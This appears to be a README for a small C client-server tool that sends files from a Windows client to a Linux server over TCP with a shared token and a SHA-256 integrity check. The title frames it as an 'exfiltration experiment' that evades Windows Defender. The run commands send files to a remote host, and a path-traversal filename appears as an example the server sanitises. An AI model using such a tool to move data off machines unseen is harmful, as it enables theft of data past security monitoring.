# Just another AD exfiltration experiment for personal use. So far, Windows Defender hasn't flagged it.

### 1. Build – Linux Server

```bash
cd project_b_tcp
gcc -O2 -Wall -Wextra -Icommon -o server linux_server/server.c common/sha256.c
```

### 3.3 Build – Windows Client (MinGW-w64)

Copy the entire `project_b_tcp` directory to your Windows VM or access it through a shared folder. Then open a MinGW-w64 terminal and run:

```bash
cd project_b_tcp

cl /O2 /W4 /Icommon /Fe:client.exe windows_client\client.c common\sha256.c /link ws2_32.lib bcrypt.lib

OR

gcc -O2 -Wall -Wextra -Icommon -o client.exe windows_client/client.c common/sha256.c -lws2_32
```

### 3.4 Run

On Ubuntu, create a directory for incoming files and start the server with your lab token, port, and maximum file size:

```bash
mkdir -p ~/fclab_incoming
./server ~/fclab_incoming "lab-secret-42" 5050 104857600
```

On Windows, set the same token and launch the client:`

```cmd
set FCLAB_TOKEN=lab-secret-42
client.exe 192.168.56.102 C:\path\to\testfile.bin
```

Alternatively, you can pass the token directly as a third argument:

```cmd
client.exe 192.168.56.102 testfile.bin lab-secret-42
```

**Running without authentication**

For isolated lab testing, authentication can also be disabled. Simply start the server without providing a token:

```bash
./server ~/fclab_incoming
```

If you still want to specify the port and maximum file size, pass an empty token explicitly:

```bash
./server ~/fclab_incoming "" 5050 104857600
```

<img width="889" height="428" alt="server" src="https://github.com/user-attachments/assets/4e0c869c-f547-40de-b5e4-0d06e8bad0e0" />


Then run the Windows client without setting `FCLAB_TOKEN` or providing a token:

```cmd
client.exe 192.168.56.102 C:\path\to\testfile.bin
```

<img width="1340" height="334" alt="client" src="https://github.com/user-attachments/assets/3054cf76-dbb0-4f59-ad13-58fd5c621bd8" />


The server displays a warning when authentication is disabled. This mode should only be used on an isolated lab network, never on a shared or production network.

If a token is configured on the server, every client must provide an exact match. Connections with missing or incorrect tokens will be rejected.

**How the transfer works**

The client calculates the file's SHA-256 hash, connects to the server, and sends a header containing the authentication token, filename, file size, and hash.

Once the server accepts the header, the client streams the file using 1472-byte application-level buffers while displaying transfer progress. After transmission, it waits for the server's integrity verification result.

On the receiving side, the server validates the token (when configured), checks the maximum allowed file size, and removes any directory information from the supplied filename.

For example, a filename such as `../../etc/passwd` is reduced to `passwd`, with the output restricted to the configured receiving directory.

After reconstructing the file, the server calculates its SHA-256 hash and reports either:

- `INTEGRITY_OK`
- `INTEGRITY_FAILED`

### 3.5 A note about authentication

The shared-token mechanism is intentionally simple. It makes the handshake easier to understand when inspecting network traffic in Wireshark or tcpdump.

The goal is to demonstrate where authentication fits into a client-server protocol, rather than provide a hardened security mechanism.

For anything beyond an isolated lab, use TLS with mutual authentication or a properly designed HMAC-based authentication mechanism instead of sending a shared token in plaintext.
